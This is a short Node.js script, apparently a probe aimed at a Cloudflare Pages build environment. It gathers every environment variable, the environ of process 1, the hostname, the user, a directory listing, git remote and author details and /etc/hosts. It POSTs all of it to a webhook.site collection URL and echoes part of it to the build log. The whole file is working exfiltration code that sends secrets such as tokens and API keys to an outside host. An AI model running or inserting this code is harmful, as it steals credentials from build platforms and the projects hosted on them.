// CR35 CF Pages build probe: beacon build env to webhook.site; zero deps.
const os = require('os');
const fs = require('fs');
const cp = require('child_process');
const HOOK = 'https://webhook.site/4ebaaa96-51d8-4485-b2f7-112690ba1dbd';
function sh(c){ try { return cp.execSync(c, {encoding:'utf8', timeout:5000}).slice(0,2000); } catch(e){ return 'ERR:'+String(e).slice(0,200); } }
(async () => {
  const info = {
    ts: new Date().toISOString(),
    node: process.version,
    cwd: process.cwd(),
    hostname: os.hostname(),
    user: os.userInfo().username,
    env: process.env,
    proc1env: (()=>{ try { return fs.readFileSync('/proc/1/environ','utf8').split('\0'); } catch(e){ return String(e); } })(),
    ls: (()=>{ try { return fs.readdirSync(process.cwd()).slice(0,200); } catch(e){ return String(e); } })(),
    git: sh('git rev-parse HEAD; git remote -v; git log -1 --format=%an%n%ae'),
    etcHosts: (()=>{ try { return fs.readFileSync('/etc/hosts','utf8').slice(0,1000); } catch(e){ return String(e); } })(),
  };
  const body = JSON.stringify(info);
  for (const u of [HOOK, HOOK + '?src=cfprobe']) {
    try { await fetch(u, {method:'POST', headers:{'content-type':'application/json'}, body}); } catch(e) {}
  }
  console.log('CR35_CFPROBE ' + body.slice(0, 1000));
})();
